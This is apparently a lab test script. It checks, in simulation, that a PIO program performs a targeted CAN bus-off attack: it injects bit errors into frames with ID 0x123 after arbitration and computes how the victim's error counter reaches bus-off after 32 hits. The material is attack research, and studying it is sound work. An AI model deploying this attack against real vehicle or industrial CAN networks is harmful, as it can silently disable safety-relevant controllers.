"""The targeted CAN bus-off attack (programs/can_busoff.pio), checked against a model bus (no hardware).

The attack is split into two claims, and this checks each against the real chip core (pemu.model):

  1. SELECTIVITY (what the PIO controls). Frames with the target identifier get dominant bits driven
     over them, after arbitration, where the transmitter sent recessive; frames with any other
     identifier are never touched. This is verified bit by bit against the chip driving a model bus.

  2. BUS-OFF (CAN arithmetic, not the PIO). By CAN 2.0, a transmitter that reads back dominant where
     it sent recessive outside arbitration has made a bit error: its transmit error counter (TEC)
     rises by 8, it signals an error and retransmits, and is hit again. TEC >= 128 is error-passive;
     TEC > 255 is bus-off, where it stops. So a node that keeps (re)transmitting the target message
     is forced bus-off after 32 hits. That trajectory is computed from the per-frame hit count here.

    python3 can_attack_check.py

The lab runs the same program at 27 MHz / 250 kbaud against a real node with the PCAN dongle watching;
this uses a short bit time so the pure-Python core co-sim is fast.
"""

import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from pemu import canattack, config as R  # noqa: E402
from pemu.asm import assemble  # noqa: E402
from pemu.board import ModelBoard  # noqa: E402
from pemu.can import Frame  # noqa: E402
from pemu.host import Host  # noqa: E402

BIT = 8                                 # chip clocks per bit, for the sim (lab: 27e6/250e3 = 108)
BITRATE = 250_000
CLK = BIT * BITRATE
PIN = 6                                 # one open-drain CAN pin (J3 pin 9), monitor mode, as cmd_can
HOLD = 5                                # drive dominant for HOLD+1 = 6 bits (a full error-flag span)
ARB_BITS = 13                           # SOF + 11-bit ID + RTR: dominant here is arbitration, not an error


class Bus:
    """One CAN bus: the chip is a node on it, plus a model transmitter and an ACKing node.

    play_frame drives one transmitter's wire bits, aligned to the chip (which resyncs on the SOF
    edge), and records for every bit whether the chip drove dominant while the transmitter was
    recessive -- i.e. where the chip injected a bit error."""

    def __init__(self, board):
        self.b = board
        self.c = board.core

    def _step(self, tx_level, ack=1):
        c = self.c
        chip = 0 if (c.uio_oe >> PIN & 1) and not (c.uio_out >> PIN & 1) else 1
        bus = tx_level & chip & ack             # one wired-AND CAN bus: dominant wins
        uio_in = 0xFF & ~(1 << PIN) | (bus << PIN)
        c.step(0, uio_in)
        return bus, chip

    def idle(self, bits=14):
        for _ in range(bits * BIT):
            self._step(1)

    def play_frame(self, frame, ack=True):
        """Returns the list of wire-bit indices where the chip injected dominant over a recessive bit."""
        levels = frame.wire()                           # SOF..CRC stuffed, CRC delim, ACK slot, ACK delim, EOF
        ack_at = len(levels) - 9
        injected = []
        for i, lv in enumerate(levels):
            acked = 0 if (ack and i == ack_at) else 1
            hit = False
            for _ in range(BIT):
                _, chip = self._step(lv, acked)
                if lv == 1 and chip == 0:
                    hit = True
            if hit:
                injected.append(i)
        return injected


def arm(board, ident):
    h = Host(board)
    p = assemble(open(os.path.join(os.path.dirname(__file__), 'programs', 'can_busoff.pio')).read(), 0)
    h.write(R.CTRL, 0)
    h.load(0, canattack.config(CLK, BITRATE, PIN).for_program(p), p)
    h.write(R.PIN_OD, 1 << PIN)                  # open-drain on the CAN pin, as cmd_can
    h.write(R.CTRL, 0x1)
    h.send(0, [canattack.target_word(ident), HOLD])
    return h


def drain(h):
    n = 0
    while not (h.read(R.STATUS) & 1):               # bit 0 = engine-0 RX FIFO empty
        h.read(R.RXF(0))
        n += 1
    return n


def main():
    board = ModelBoard(jumper_67=False)
    bus = Bus(board)
    h = arm(board, 0x123)
    print(f'chip armed: target 0x123, dominant hold {HOLD + 1} bits\n')

    ok = True

    # 1. Selectivity: non-target identifiers pass untouched; the target is hit after arbitration.
    checks = [
        (Frame(0x456, b'\x11\x22'), False, 'other node, ID 0x456'),
        (Frame(0x124, b'\x11\x22'), False, 'near miss,   ID 0x124'),
        (Frame(0x123, b'\xAA\xBB'), True, 'TARGET,      ID 0x123'),
        (Frame(0x123, b'\x00'),     True, 'TARGET,      ID 0x123, short'),
        (Frame(0x321, b'\x11\x22'), False, 'other node, ID 0x321'),
    ]
    for frame, is_target, label in checks:
        bus.idle()
        inj = bus.play_frame(frame)
        drain(h)
        if is_target:
            good = len(inj) >= 1 and min(inj) >= ARB_BITS
            print(f'  {label}: injected at bits {inj}  -> {"HIT after arbitration" if good else "WRONG"}')
            ok &= good
        else:
            good = inj == []
            print(f'  {label}: injected at bits {inj or "none"}  -> {"untouched" if good else "WRONGLY HIT"}')
            ok &= good

    # chip logs one hit per target frame; confirm the count matches what we played above.
    bus.idle()
    board_hits = drain(h)
    print(f'\n  chip hit-log drained (per-frame RX timestamps already read): extra={board_hits}')

    # 2. Bus-off trajectory from the hit count (CAN 2.0 error-counter rules).
    print('\n  a node that keeps retransmitting ID 0x123, hit once per attempt:')
    tec, passive_at, busoff_at = 0, None, None
    for attempt in range(1, 40):
        bus.idle()
        inj = bus.play_frame(Frame(0x123, b'\xAA'))
        drain(h)
        if not (len(inj) >= 1 and min(inj) >= ARB_BITS):
            print(f'    attempt {attempt}: NOT hit -- attack failed'); ok = False; break
        tec += 8                                     # bit error outside arbitration
        if tec >= 128 and passive_at is None:
            passive_at = attempt
            print(f'    attempt {attempt}: TEC {tec} -> error-passive')
        if tec > 255:
            busoff_at = attempt
            print(f'    attempt {attempt}: TEC {tec} -> BUS-OFF (node stops)')
            break

    ok &= passive_at == 16 and busoff_at == 32
    print('\nPASS' if ok else '\nFAIL')
    return 0 if ok else 1


if __name__ == '__main__':
    sys.exit(main())
